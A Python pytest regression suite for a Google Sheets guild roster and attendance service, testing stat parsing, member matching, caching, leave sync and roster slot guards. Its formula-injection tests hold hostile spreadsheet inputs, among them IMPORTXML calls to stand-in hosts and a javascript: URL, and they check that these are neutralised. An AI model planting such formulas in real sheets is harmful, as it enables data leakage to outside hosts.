"""
Focused regression tests for TASK-P1-06 Step 1.6B-Consolidated:
Google Sheets transition safety fixes (MUST FIX findings):
  - B05-F17: Formula injection neutralization & safe HYPERLINK URL validation
  - B05-F06: Two-pass exact-first then unique-normalized identity matching; no substring match
  - B05-F05: find_db_member_row SQLite alias lookup with fetch_all=True & ambiguity rejection
  - B05-F07: Mapping cache scoped by sheet_id, empty refresh handling, inactive row filtering
  - B05-F09: Multi-event LOA column selection in record_loa_to_attendance_sheet
  - B05-F10: Blank-cell LOA preservation & event-scoped sync in sync_sheet_attendance_to_db
  - B05-F13: Full A:AH snapshot/reset, mandatory archive before wipe, Attendance row history clear
  - B05-F14: Roster slot occupant/vacancy/duplicate-IGN verification & lock serialization
  - B05-F20: safe_float_stat explicit small-percentage ("0.5%") & safe_enhancement_stat decimal parsing
"""

from unittest.mock import MagicMock, patch
import pytest

import database
from services import gl_absent_sync, sheets
from services.sheets_engine.formatting import (
    format_safe_hyperlink_formula,
    safe_enhancement_stat,
    safe_float_stat,
    sanitize_sheet_cell_text,
)


# ---------------------------------------------------------------------------
# 1. B05-F20: safe_float_stat & safe_enhancement_stat
# ---------------------------------------------------------------------------

def test_b05_f20_safe_float_stat_small_percentage_and_fraction():
    # Explicit "0.5%" must stay 0.5, NOT be multiplied by 100 to 50.0
    assert safe_float_stat("0.5%", is_percentage=True) == 0.5
    assert safe_float_stat("0.25%", is_percentage=True) == 0.25
    assert safe_float_stat("50%", is_percentage=True) == 50.0
    # Raw decimal fraction without '%' sign is scaled when is_percentage=True
    assert safe_float_stat(0.5, is_percentage=True) == 50.0
    assert safe_float_stat(0.005, is_percentage=True) == 0.5
    # Booleans and empty inputs return 0.0
    assert safe_float_stat(True, is_percentage=True) == 0.0
    assert safe_float_stat(None, is_percentage=True) == 0.0


def test_b05_f20_safe_enhancement_stat_decimals_and_negatives():
    # Decimal string "60.0" or float 60.0 must become ("60", 60), NOT ("600", 600)
    assert safe_enhancement_stat("60.0") == ("60", 60)
    assert safe_enhancement_stat(60.0) == ("60", 60)
    assert safe_enhancement_stat("60.0 / 55.0") == ("60 / 55", 55)
    assert safe_enhancement_stat("+60 / +55") == ("60 / 55", 55)
    # Negative values and booleans must be rejected
    assert safe_enhancement_stat("-5") == ("", 0)
    assert safe_enhancement_stat(-10) == ("", 0)
    assert safe_enhancement_stat(True) == ("", 0)


# ---------------------------------------------------------------------------
# 2. B05-F17: Formula injection neutralization & safe HYPERLINK validation
# ---------------------------------------------------------------------------

def test_b05_f17_sanitize_sheet_cell_text_and_hyperlink():
    assert sanitize_sheet_cell_text('=IMPORTXML("http://evil.tld","//*")') == '\'=IMPORTXML("http://evil.tld","//*")'
    assert sanitize_sheet_cell_text("  +SUM(A1:A5)") == "'  +SUM(A1:A5)"
    assert sanitize_sheet_cell_text("-1+1") == "'-1+1"
    assert sanitize_sheet_cell_text("@cmd") == "'@cmd"
    assert sanitize_sheet_cell_text("NormalPlayer") == "NormalPlayer"

    # Valid http/https and relative paths succeed
    assert format_safe_hyperlink_formula("https://cdn.discordapp.com/pic.png") == (
        '=HYPERLINK("https://cdn.discordapp.com/pic.png", "View Picture ↗")'
    )
    assert format_safe_hyperlink_formula("/uploads/pic.png") == (
        '=HYPERLINK("http://localhost:8000/uploads/pic.png", "View Picture ↗")'
    )
    # Quotes or formula breakouts in URL are rejected to "N/A"
    malicious_url = 'https://evil.example/x", "pwn") & IMPORTXML("https://evil.example'
    assert format_safe_hyperlink_formula(malicious_url) == "N/A"
    assert format_safe_hyperlink_formula("javascript:alert(1)") == "N/A"


def test_b05_f17_sync_to_google_sheets_escapes_formulas(monkeypatch):
    mock_ws = MagicMock()
    mock_sh = MagicMock()
    mock_sh.worksheet.return_value = mock_ws
    mock_client = MagicMock()
    mock_client.open_by_key.return_value = mock_sh

    monkeypatch.setattr(sheets.config, "GOOGLE_SHEET_ID", "sheet-123")
    monkeypatch.setattr(sheets, "get_gspread_client", lambda: mock_client)
    monkeypatch.setattr(sheets.database, "get_active_game_profile", lambda: {"sheet_tab_name": "Main Roster"})

    ok = sheets.sync_to_google_sheets({
        "username": "=CMD()",
        "ign": "+EvilPilot",
        "current_class": "High Wizard",
        "alt_class": "-Alt",
        "title": "@Rank",
        "gears": "=1+1",
        "screenshot_url": 'http://evil.tld/", "x")',
        "approved_by": "Officer",
        "notes": "=HYPERLINK()",
        "field_data": "{}",
    })
    assert ok is True
    appended_row = mock_ws.append_row.call_args[0][0]
    assert appended_row[1] == "'=CMD()"
    assert appended_row[2] == "'+EvilPilot"
    assert appended_row[4] == "'-Alt"
    assert appended_row[5] == "'@Rank"
    assert appended_row[6] == "'=1+1"
    assert appended_row[7] == "N/A"
    assert appended_row[9] == "'=HYPERLINK()"


# ---------------------------------------------------------------------------
# 3. B05-F06 & B05-F05: Unique row matching, no substring match, fetch_all aliases
# ---------------------------------------------------------------------------

def test_b05_f06_update_single_member_attendance_no_substring_and_missing_header(monkeypatch):
    mock_ws = MagicMock()
    mock_ws.title = "Elite"
    mock_ws.get_all_values.return_value = [
        ["Member", "2026-04-01", "2026-04-02"],
        ["ProPlayer", "Yes", "Yes"],
        ["Pro", "No", "No"],
    ]
    mock_sh = MagicMock()
    mock_sh.worksheets.return_value = [mock_ws]
    mock_client = MagicMock()
    mock_client.open_by_key.return_value = mock_sh
    monkeypatch.setattr(sheets, "get_gspread_client", lambda: mock_client)

    # Searching for "Pro" must update row 3 ("Pro"), NOT row 2 ("ProPlayer")
    ok = sheets.update_single_member_attendance_in_sheet(
        sheet_tab="Elite",
        member_name="Pro",
        is_attending=True,
        column_name="2026-04-02",
        sheet_id="sheet-1",
    )
    assert ok is True
    mock_ws.update.assert_called_once_with(
        range_name="C3",
        values=[["Yes"]],
        value_input_option="USER_ENTERED",
    )

    # Searching for "Shadow" when only "ShadowGaming" exists must NOT substring-match
    mock_ws.update.reset_mock()
    mock_ws.get_all_values.return_value = [
        ["Member", "2026-04-01"],
        ["ShadowGaming", "Yes"],
    ]
    assert sheets.update_single_member_attendance_in_sheet(
        sheet_tab="Elite",
        member_name="Shadow",
        is_attending=False,
        column_name="2026-04-01",
        sheet_id="sheet-1",
    ) is False
    mock_ws.update.assert_not_called()

    # Specifying a non-existent column_name must return False instead of overwriting Col B
    assert sheets.update_single_member_attendance_in_sheet(
        sheet_tab="Elite",
        member_name="ShadowGaming",
        is_attending=False,
        column_name="2099-12-31",
        sheet_id="sheet-1",
    ) is False
    mock_ws.update.assert_not_called()


def test_b05_f06_two_pass_exact_beats_earlier_normalized_and_rejects_collision(monkeypatch):
    mock_db_ws = MagicMock()
    # Row 2 is "A-B" (normalized "ab"), Row 3 is exact "AB" (normalized "ab")
    rows_with_exact = [
        ["IGN", "Class"],
        ["A-B", "Sniper"],
        ["AB", "Paladin"],
    ]
    # Exact match on "AB" must resolve to Row 3 (1-indexed), not Row 2
    assert sheets.find_db_member_row(rows_with_exact, "AB") == 3

    # Querying "A.B" (neither exact; both Row 2 and Row 3 normalize to "ab") must reject ambiguity (-1)
    assert sheets.find_db_member_row(rows_with_exact, "A.B") == -1

    # Verify update_sheet_member_card_census also uses two-pass resolution
    mock_db_ws.get_all_values.return_value = rows_with_exact
    mock_sh = MagicMock()
    mock_sh.worksheets.return_value = [mock_db_ws]
    mock_db_ws.title = "DB"
    mock_client = MagicMock()
    mock_client.open_by_key.return_value = mock_sh
    monkeypatch.setattr(sheets, "get_gspread_client", lambda: mock_client)

    ok, matched = sheets.update_sheet_member_card_census("AB", "both", custom_sheet_id="s1")
    assert ok is True
    assert matched == "AB"
    mock_db_ws.update.assert_called_once_with(
        range_name="AE3:AH3",
        values=[[True, True, True, False]],
        value_input_option="USER_ENTERED",
    )


def test_b05_f05_find_db_member_row_fetches_all_sqlite_aliases(monkeypatch):
    calls = []

    def fake_execute_query(query, params=(), fetch_one=False, fetch_all=False, **kwargs):
        calls.append({"query": query, "fetch_all": fetch_all})
        # Return multiple alias rows; target matches the SECOND row
        return [
            {"ign": "FirstUser", "previous_ign": "OldFirst"},
            {"ign": "ActiveHero", "previous_ign": "LegacyHero"},
        ]

    monkeypatch.setattr(database, "execute_query", fake_execute_query)
    monkeypatch.setattr(sheets, "get_sheet_mapping_members", lambda **kw: {})

    all_vals = [
        ["IGN", "Class"],
        ["SomeoneElse", "Bard"],
        ["ActiveHero", "Lord Knight"],
    ]
    row_idx = sheets.find_db_member_row(all_vals, "LegacyHero")
    assert row_idx == 3
    assert calls and calls[0]["fetch_all"] is True


# ---------------------------------------------------------------------------
# 4. B05-F07: Mapping cache scoped by sheet_id, empty refresh, status filter
# ---------------------------------------------------------------------------

def test_b05_f07_mapping_cache_scoped_by_sheet_id_and_filters_inactive(monkeypatch):
    sheets.clear_sheet_mapping_cache()

    ws_map_1 = MagicMock()
    ws_map_1.title = "Mapping"
    ws_map_1.get_all_values.return_value = [
        ["Discord ID", "Discord Name", "IGN", "Class", "Status"],
        ["111", "UserA", "Alpha", "Sniper", "Mapped"],
        ["222", "UserB", "RetiredPilot", "Paladin", "Inactive"],
    ]
    sh_1 = MagicMock()
    sh_1.worksheets.return_value = [ws_map_1]

    ws_map_2 = MagicMock()
    ws_map_2.title = "Mapping"
    ws_map_2.get_all_values.return_value = [
        ["Discord ID", "Discord Name", "IGN", "Class", "Status"],
        ["333", "UserC", "Bravo", "Creator", "Mapped"],
    ]
    sh_2 = MagicMock()
    sh_2.worksheets.return_value = [ws_map_2]

    mock_client = MagicMock()
    mock_client.open_by_key.side_effect = lambda sid: sh_1 if sid == "sheet-A" else sh_2
    monkeypatch.setattr(sheets, "get_gspread_client", lambda: mock_client)

    res_a = sheets.get_sheet_mapping_members(custom_sheet_id="sheet-A")
    assert "alpha" in res_a
    # Inactive row must be skipped
    assert "retiredpilot" not in res_a

    # Calling with a different sheet_id must NOT return sheet-A's cached dict
    res_b = sheets.get_sheet_mapping_members(custom_sheet_id="sheet-B")
    assert "bravo" in res_b
    assert "alpha" not in res_b

    # If sheet-A is later cleared to header-only and force_refresh=True, it must return {}
    ws_map_1.get_all_values.return_value = [["Discord ID", "Discord Name", "IGN", "Class", "Status"]]
    res_a_empty = sheets.get_sheet_mapping_members(custom_sheet_id="sheet-A", force_refresh=True)
    assert res_a_empty == {}


# ---------------------------------------------------------------------------
# 5. B05-F09 & B05-F10: GL Absent Sync multi-event & blank-cell safety
# ---------------------------------------------------------------------------

def test_b05_f09_record_loa_matches_both_match_1_and_match_2(monkeypatch):
    mock_ws_att = MagicMock()
    mock_ws_att.id = 999111
    headers = [
        "Member",
        "2026-04-05 Guild League Match 1",
        "2026-04-05 Guild League Match 2",
        "2026-04-05 Siege",
    ]
    col_a = ["Member", "StarPilot"]
    mock_ws_att.row_values.return_value = headers
    mock_ws_att.col_values.return_value = col_a

    mock_sh = MagicMock()
    mock_sh.worksheet.return_value = mock_ws_att
    mock_gc = MagicMock()
    mock_gc.open_by_key.return_value = mock_sh

    monkeypatch.setattr(gl_absent_sync, "get_gspread_client", lambda: mock_gc)
    monkeypatch.setattr(gl_absent_sync, "sync_gl_roster_tables", lambda *a, **kw: {"success": True})

    res = gl_absent_sync.record_loa_to_attendance_sheet(
        ign="StarPilot",
        status="ABSENT",
        target_date_utc7="2026-04-05",
        events=["GUILD_LEAGUE_MATCH_1", "GUILD_LEAGUE_MATCH_2"],
        notes="Out of town",
    )
    assert res["success"] is True
    # Both col 2 (Match 1) and col 3 (Match 2) must be updated!
    assert res["cols_updated"] == [2, 3]
    note_reqs = mock_sh.batch_update.call_args[0][0]["requests"]
    assert note_reqs[0]["updateCells"]["range"]["sheetId"] == 999111


def test_b05_f10_sync_sheet_attendance_to_db_preserves_loas_on_blank_and_scopes_events(tmp_path, monkeypatch):
    db_file = str(tmp_path / "test_b05_f10.db")
    import db.connection as db_conn
    monkeypatch.setattr(database, "DB_PATH", db_file)
    monkeypatch.setattr(db_conn, "DB_PATH", db_file)
    monkeypatch.setattr(db_conn, "IS_POSTGRES", False)
    database.init_db()

    active_date = "2026-04-05"
    # 1) BlankCellPilot has an active Discord LOA; sheet cells are blank "" -> MUST NOT be cancelled!
    database.record_loa(
        message_id="discord_msg_101",
        user_id="1001",
        ign="BlankCellPilot",
        status="ABSENT",
        affected_events=["GUILD_LEAGUE"],
        target_date_utc7=active_date,
        raw_text="absent gl",
    )
    # 2) SiegePilot has a SIEGE-only LOA on the same date; marked Present in GL -> SIEGE LOA must survive!
    database.record_loa(
        message_id="discord_msg_202",
        user_id="1002",
        ign="SiegePilot",
        status="ABSENT",
        affected_events=["SIEGE"],
        target_date_utc7=active_date,
        raw_text="absent siege",
    )
    # 3) PresentGLPilot has a GL LOA; explicitly marked Present in GL -> GL LOA should be cancelled
    database.record_loa(
        message_id="discord_msg_303",
        user_id="1003",
        ign="PresentGLPilot",
        status="ABSENT",
        affected_events=["GUILD_LEAGUE"],
        target_date_utc7=active_date,
        raw_text="absent gl",
    )

    mock_ws_att = MagicMock()
    headers = [
        "Member",
        f"{active_date} Guild League Match 1",
        f"{active_date} Guild League Match 2",
    ]
    mock_ws_att.row_values.return_value = headers
    mock_ws_att.get_all_values.return_value = [
        headers,
        ["BlankCellPilot", "", ""],
        ["SiegePilot", "Present", "Present"],
        ["PresentGLPilot", "Present", "Present"],
        ["Match1OnlyPilot", "Absent", "Present"],
    ]
    mock_sh = MagicMock()
    mock_sh.worksheet.return_value = mock_ws_att
    mock_gc = MagicMock()
    mock_gc.open_by_key.return_value = mock_sh
    monkeypatch.setattr(gl_absent_sync, "get_gspread_client", lambda: mock_gc)

    res = gl_absent_sync.sync_sheet_attendance_to_db(active_date)
    assert res["success"] is True

    active_loas = {l["ign"]: l for l in database.get_active_loas_for_date(active_date)}
    # BlankCellPilot's LOA is untouched
    assert "BlankCellPilot" in active_loas
    assert active_loas["BlankCellPilot"]["message_id"] == "discord_msg_101"
    # SiegePilot's SIEGE LOA is preserved even though GL columns are Present
    assert "SiegePilot" in active_loas
    assert active_loas["SiegePilot"]["affected_events"] == ["SIEGE"]
    # PresentGLPilot's GL LOA was cleared
    assert "PresentGLPilot" not in active_loas
    # Match1OnlyPilot's sheet-imported LOA is scoped to GUILD_LEAGUE_MATCH_1 (not widened to ["ALL"])
    assert "Match1OnlyPilot" in active_loas
    assert active_loas["Match1OnlyPilot"]["affected_events"] == ["GUILD_LEAGUE_MATCH_1"]


# ---------------------------------------------------------------------------
# 6. B05-F13 & B05-F14: Roster slot replacement & addition guards
# ---------------------------------------------------------------------------

def test_b05_f13_and_f14_replace_roster_member_guards_and_full_wipe(monkeypatch):
    mock_db_ws = MagicMock()
    # Build 34-column row (A..AH) for OldMember at row 5
    old_row_34 = [
        "OldMember", "Sniper", "85000", "ADL", "Champion", "PilotX", "DPS",
        "500000", "25000", "0", "3000", "2500", "45%", "0%", "30%", "0%",
        "20%", "0%", "15%", "15%", "50%", "25%", "30%", "0%", "10%",
        "60", "55", "50",
        "TRUE", "YES", "TRUE", "FALSE", "FALSE", "FALSE",
    ]
    mock_db_ws.get_values.side_effect = lambda rng: (
        [old_row_34] if rng == "A5:AH5" else [["OldMember"], ["ExistingOther"]]
    )

    mock_archive_ws = MagicMock()
    mock_archive_ws.title = "ARCHIVE"
    mock_att_ws = MagicMock()
    mock_att_ws.title = "Attendance"
    mock_att_ws.row_values.return_value = ["OldMember", "Present", "Absent", "Present"]
    mock_gl_ws = MagicMock()
    mock_gl_ws.title = "Guidelines"

    mock_sh = MagicMock()
    mock_sh.worksheets.return_value = [mock_archive_ws]

    def get_ws(name):
        if name == "DB":
            return mock_db_ws
        if name == "Attendance":
            return mock_att_ws
        if name == "Guidelines":
            return mock_gl_ws
        raise Exception(name)

    mock_sh.worksheet.side_effect = get_ws
    mock_client = MagicMock()
    mock_client.open_by_key.return_value = mock_sh
    monkeypatch.setattr(sheets, "get_gspread_client", lambda: mock_client)

    # 1) B05-F14: Occupant mismatch must abort before archiving or mutating
    mismatch_res = sheets.replace_roster_member(
        old_ign="WrongOccupant",
        target_row=5,
        new_member_data={"ign": "NewRecruit", "class": "Paladin"},
    )
    assert mismatch_res["success"] is False
    assert "mismatch" in mismatch_res["error"].lower()
    mock_archive_ws.append_row.assert_not_called()
    mock_db_ws.batch_update.assert_not_called()

    # 2) B05-F13: If archive_displaced_member fails, replacement must abort before wiping DB
    with patch.object(sheets, "archive_displaced_member", return_value=False):
        arch_fail = sheets.replace_roster_member(
            old_ign="OldMember",
            target_row=5,
            new_member_data={"ign": "NewRecruit", "class": "Paladin"},
        )
        assert arch_fail["success"] is False
        mock_db_ws.batch_update.assert_not_called()

    # 3) Successful replacement snapshots Q:Y & AC:AH, wipes H:Y and AC:AH, and clears Attendance row history
    ok_res = sheets.replace_roster_member(
        old_ign="OldMember",
        target_row=5,
        new_member_data={"ign": "NewRecruit", "class": "Paladin"},
    )
    assert ok_res["success"] is True
    mock_archive_ws.append_row.assert_called_once()
    archived_stats_json = mock_archive_ws.append_row.call_args[0][0][10]
    assert '"pvp_pdmg": "20%"' in archived_stats_json
    assert '"ult_response": "YES"' in archived_stats_json

    db_batch = mock_db_ws.batch_update.call_args[0][0]
    ranges_written = {item["range"]: item["values"] for item in db_batch}
    assert "H5:P5" in ranges_written
    assert len(ranges_written["H5:P5"][0]) == 9
    assert "Q5:Y5" in ranges_written
    assert len(ranges_written["Q5:Y5"][0]) == 9
    assert "AC5:AH5" in ranges_written
    assert ranges_written["AC5:AH5"] == [[False, "", "", "", "", ""]]

    # Attendance row 5 label updated and history cells cleared
    mock_att_ws.update_acell.assert_called_once_with("A5", "NewRecruit")
    mock_att_ws.batch_update.assert_called_once()


def test_b05_f14_add_new_roster_member_rejects_occupied_slot_and_duplicate_ign(monkeypatch):
    mock_db_ws = MagicMock()
    mock_sh = MagicMock()
    mock_sh.worksheet.return_value = mock_db_ws
    mock_client = MagicMock()
    mock_client.open_by_key.return_value = mock_sh
    monkeypatch.setattr(sheets, "get_gspread_client", lambda: mock_client)

    # Occupied target row must be rejected
    mock_db_ws.get_values.side_effect = lambda rng: (
        [["OccupiedPilot"]] if rng == "A10:A10" else [["OccupiedPilot"]]
    )
    res_occ = sheets.add_new_roster_member_at_row(
        target_row=10,
        new_member_data={"ign": "FreshPilot", "class": "Bard"},
    )
    assert res_occ["success"] is False
    assert "occupied" in res_occ["error"].lower()
    mock_db_ws.batch_update.assert_not_called()

    # Vacant target row but duplicate IGN on another row must be rejected
    mock_db_ws.get_values.side_effect = lambda rng: (
        [[""]] if rng == "A10:A10" else [["ExistingPilot"], [""]]
    )
    res_dup = sheets.add_new_roster_member_at_row(
        target_row=10,
        new_member_data={"ign": "ExistingPilot", "class": "Bard"},
    )
    assert res_dup["success"] is False
    assert "already exists" in res_dup["error"].lower()
    mock_db_ws.batch_update.assert_not_called()
